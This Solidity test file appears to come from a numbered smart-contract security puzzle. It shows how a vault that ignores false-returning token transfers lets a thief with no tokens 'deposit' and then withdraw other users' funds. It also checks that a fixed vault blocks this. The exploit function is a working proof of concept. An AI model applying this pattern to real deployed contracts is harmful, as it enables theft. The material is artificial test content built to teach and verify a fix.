// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {TokenVault, IERC20} from "../src/TokenVault.sol";
import {TokenVaultFixed, IERC20 as IERC20F} from "../src/TokenVaultFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
contract FalseyToken { // returns false instead of reverting, like some older tokens
    mapping(address => uint256) public balanceOf; mapping(address => mapping(address => uint256)) public allowance;
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }
    function transfer(address to, uint256 a) external returns (bool) { if (balanceOf[msg.sender] < a) return false; balanceOf[msg.sender] -= a; balanceOf[to] += a; return true; }
    function transferFrom(address f, address to, uint256 a) external returns (bool) { if (balanceOf[f] < a || allowance[f][msg.sender] < a) return false; allowance[f][msg.sender] -= a; balanceOf[f] -= a; balanceOf[to] += a; return true; }
}
interface IVault { function deposit(uint256) external; function withdraw(uint256) external; }
contract Puzzle016Test {
    address thief = address(0xBAD); FalseyToken tok;
    function _deploy(bool f) internal returns (IVault v) { tok = new FalseyToken(); v = f ? IVault(address(new TokenVaultFixed(IERC20F(address(tok))))) : IVault(address(new TokenVault(IERC20(address(tok))))); address u = address(0xA11CE); tok.mint(u, 1000); vm.prank(u); tok.approve(address(v), 1000); vm.prank(u); v.deposit(1000); }
    // the thief owns no tokens and approves nothing, but "deposits" 1000 anyway
    function _exploit(IVault v) internal { vm.prank(thief); v.deposit(1000); vm.prank(thief); v.withdraw(1000); }
    function test_exploitWorksOnVulnerable() public { IVault v = _deploy(false); _exploit(v); require(tok.balanceOf(thief) == 1000, "withdrew tokens never deposited"); }
    function test_exploitFailsOnFixed() public { IVault v = _deploy(true); try this.exploitExt(v) {} catch {} require(tok.balanceOf(thief) == 0 && tok.balanceOf(address(v)) == 1000, "safe"); }
    function exploitExt(IVault v) external { _exploit(v); }
    function _normal(IVault v) internal { address u = address(0xB0B); tok.mint(u, 50); vm.prank(u); tok.approve(address(v), 50); vm.prank(u); v.deposit(50); vm.prank(u); v.withdraw(50); require(tok.balanceOf(u) == 50, "ok"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
